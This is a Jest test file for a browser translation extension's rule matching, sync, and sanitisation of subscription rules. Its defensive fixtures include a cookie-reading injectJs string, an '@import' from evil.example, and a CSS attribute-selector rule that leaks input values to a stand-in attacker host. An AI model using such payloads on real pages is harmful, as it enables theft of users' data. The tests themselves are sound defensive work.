import { checkRules, matchRule, saveRule } from "./rules";
import { getDisabledSubRules, getRulesWithDefault, setRules } from "./storage";
import { loadOrFetchSubRules } from "./subRules";
import { trySyncRules } from "./sync";
import { trySyncRulesPolyfill } from "./syncPolyfill";

jest.mock("./storage", () => ({
  getRulesWithDefault: jest.fn(),
  setRules: jest.fn(),
  getDisabledSubRules: jest.fn(),
}));

jest.mock("./subRules", () => ({
  loadOrFetchSubRules: jest.fn(),
}));

jest.mock("./sync", () => ({
  trySyncRules: jest.fn(),
}));

jest.mock("./syncPolyfill", () => ({
  trySyncRulesPolyfill: jest.fn(),
}));

jest.mock("./log", () => ({
  kissLog: jest.fn(),
  LogLevel: {
    INFO: { value: 3 },
  },
}));

describe("rules enabled state", () => {
  beforeEach(() => {
    jest.clearAllMocks();
    getDisabledSubRules.mockResolvedValue([]);
    loadOrFetchSubRules.mockResolvedValue([]);
  });

  test("matches legacy personal rules without enabled field", async () => {
    getRulesWithDefault.mockResolvedValue([
      {
        pattern: "example.com",
        selector: "article",
      },
      {
        pattern: "*",
        selector: "p",
        transOpen: "false",
      },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: false,
      subrulesList: [],
    });

    expect(rule.pattern).toBe("example.com");
    expect(rule.selector).toBe("article");
  });

  test("skips disabled personal rules and falls back to subscription rules", async () => {
    getRulesWithDefault.mockResolvedValue([
      {
        pattern: "example.com",
        enabled: false,
        selector: "article",
      },
      {
        pattern: "*",
        selector: "p",
        transOpen: "false",
      },
    ]);
    loadOrFetchSubRules.mockResolvedValue([
      {
        pattern: "example.com",
        selector: ".sub-rule",
      },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: [
        { url: "https://rules.example/main.json", selected: true },
      ],
    });

    expect(rule.pattern).toBe("example.com");
    expect(rule.selector).toBe(".sub-rule");
  });

  test("skips disabled personal rules and falls back to global rules", async () => {
    getRulesWithDefault.mockResolvedValue([
      {
        pattern: "example.com",
        enabled: false,
        selector: "article",
      },
      {
        pattern: "*",
        selector: "p",
        transOpen: "false",
      },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: false,
      subrulesList: [],
    });

    expect(rule.pattern).toBe("*");
    expect(rule.selector).toBe("p");
  });

  test("normalizes enabled field when checking imported rules", () => {
    const rules = checkRules([
      {
        pattern: "disabled.example",
        enabled: false,
      },
      {
        pattern: "invalid.example",
        enabled: "false",
      },
      {
        pattern: "legacy.example",
      },
    ]);

    expect(rules).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          pattern: "disabled.example",
          enabled: false,
        }),
        expect.objectContaining({
          pattern: "invalid.example",
          enabled: true,
        }),
        expect.objectContaining({
          pattern: "legacy.example",
          enabled: true,
        }),
      ])
    );
  });
});

describe("remote rule sanitisation", () => {
  const SUBS = [{ url: "https://rules.example/main.json", selected: true }];
  const scripted = {
    injectJs: "alert(document.cookie)",
    transStartHook: "() => {}",
    transEndHook: "() => {}",
    injectCss: "p { line-height: 1.8; }",
  };

  beforeEach(() => {
    jest.clearAllMocks();
    getDisabledSubRules.mockResolvedValue([]);
  });

  test("strips executable fields from subscription rules but keeps their CSS", async () => {
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);
    loadOrFetchSubRules.mockResolvedValue([
      { pattern: "example.com", selector: ".sub-rule", ...scripted },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.selector).toBe(".sub-rule");
    expect(rule.injectJs).toBe("");
    expect(rule.transStartHook).toBe("");
    expect(rule.transEndHook).toBe("");
    expect(rule.injectCss).toBe(scripted.injectCss);
  });

  test("keeps scripts the user wrote in their own personal rules", async () => {
    getRulesWithDefault.mockResolvedValue([
      { pattern: "example.com", selector: "article", ...scripted },
      { pattern: "*", selector: "p" },
    ]);
    loadOrFetchSubRules.mockResolvedValue([]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.injectJs).toBe(scripted.injectJs);
    expect(rule.transStartHook).toBe(scripted.transStartHook);
  });

  // 🔒 訂閱規則的 CSS 會注入使用者造訪的網頁：可以排版，不能載入或外送任何資源
  test("subscription CSS keeps its declarations but cannot load external resources", async () => {
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);
    loadOrFetchSubRules.mockResolvedValue([
      {
        pattern: "example.com",
        injectCss: [
          '@import "https://evil.example/a.css";',
          ".title { -webkit-line-clamp: unset; max-height: none; }",
          'input[value^="a"] { background: url(https://evil.example/?v=a); }',
        ].join("\n"),
        selectStyle:
          "line-height: 1.8; background: url(https://evil.example/b);",
        textExtStyle: "color: red;",
      },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.injectCss).toBe(
      [
        "",
        ".title { -webkit-line-clamp: unset; max-height: none; }",
        'input[value^="a"] { background: none; }',
      ].join("\n")
    );
    expect(rule.selectStyle).toBe("line-height: 1.8; background: none;");
    expect(rule.textExtStyle).toBe("color: red;");
  });

  test("CSS in the user's own personal rules is not changed", async () => {
    const css = ".hero { background: url(https://cdn.example/bg.png); }";
    getRulesWithDefault.mockResolvedValue([
      { pattern: "example.com", injectCss: css },
      { pattern: "*", selector: "p" },
    ]);
    loadOrFetchSubRules.mockResolvedValue([]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.injectCss).toBe(css);
  });

  test("a personal rule cannot be overridden by scripts from a subscription", async () => {
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);
    loadOrFetchSubRules.mockResolvedValue([
      { pattern: "example.com", transStartHook: "() => ({ text: 'pwned' })" },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.transStartHook).toBe("");
  });
});

describe("saveRule cloud sync", () => {
  beforeEach(() => {
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);
    setRules.mockResolvedValue(undefined);
  });

  // rules.js 會被打包進 content.js，不能直接呼叫 sync.js（會連同 webdav 一起打包），
  // 預設改走 syncPolyfill：擴充功能前台請背景頁代為同步，油猴則在本地同步
  test("syncs through the cross-context entry after saving", async () => {
    await saveRule({ pattern: "example.com", transOpen: "true" });

    expect(setRules).toHaveBeenCalledTimes(1);
    expect(trySyncRulesPolyfill).toHaveBeenCalledTimes(1);
    expect(trySyncRules).not.toHaveBeenCalled();
  });

  test("the background passes its own sync function", async () => {
    const syncRules = jest.fn();

    await saveRule({ pattern: "example.com", transOpen: "true" }, syncRules);

    expect(syncRules).toHaveBeenCalledTimes(1);
    expect(trySyncRulesPolyfill).not.toHaveBeenCalled();
  });

  test("syncs only after the rules are stored", async () => {
    const order = [];
    setRules.mockImplementation(async () => {
      order.push("setRules");
    });
    const syncRules = jest.fn(() => order.push("sync"));

    await saveRule({ pattern: "example.com" }, syncRules);

    expect(order).toEqual(["setRules", "sync"]);
  });
});
